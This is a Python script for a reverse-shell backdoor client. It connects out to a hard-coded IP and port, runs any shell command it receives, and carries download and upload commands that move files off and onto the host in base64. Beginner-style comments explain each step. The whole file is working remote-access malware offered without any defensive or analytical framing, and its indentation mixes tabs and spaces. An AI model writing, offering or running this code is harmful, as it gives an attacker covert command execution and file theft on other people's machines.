import socket
import json
import subprocess
import base64
#Helps our program run system commands(terminal commands)
import os
def server(ip,port):
        global connection
        connection=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
        connection.connect((ip,port))

def send(data):
        commands=json.dumps(data)
        #Simply convert data to send into json format
        connection.send(commands.encode('utf-8'))
        #We send commands and encode them in utf-8 format

def recieve():
        data=' '
        while True:
                try:
                        data+= connection.recv(1024).decode('utf-8')
                        return json.loads(data)
                except ValueError:
                        continue
def runn():
	while True:
		try:
			cmd=recieve()
			if cmd == 'exit':
                                break
			elif cmd[:2] =='cd' and len(cmd) > 1:
				os.chdir(cmd[3:])# eg cd desktop . Index of d of desktop start from 3 so 3:
			elif cmd[:8] == 'download':
				with open(cmd[9:], 'rb') as f:
					send(base64.b64encode(f.read()).decode('utf-8'))
			elif cmd[:6] == 'upload':
				with open(cmd[7:],'wb') as f:
					file_data= recieve()
					f.write(base64.b64decode(file_data))
			else:
                        
				process =subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stdin=subprocess.PIPE,stderr=subprocess.PIPE,universal_newlines=True)
        #subprocess.Popen Starts a new process (runs a command) stdout means Capture normal output stderr(capture errors too)stdi>
        #universal_newlines=True Output is returned as string instead of bytes
				result =process.stdout.read() + process.stderr.read()
				send(result)
		except Exception as e:
				send(f"[FATAL ERROR] {str(e)}")
server("192.168.29.142",4444)
runn()

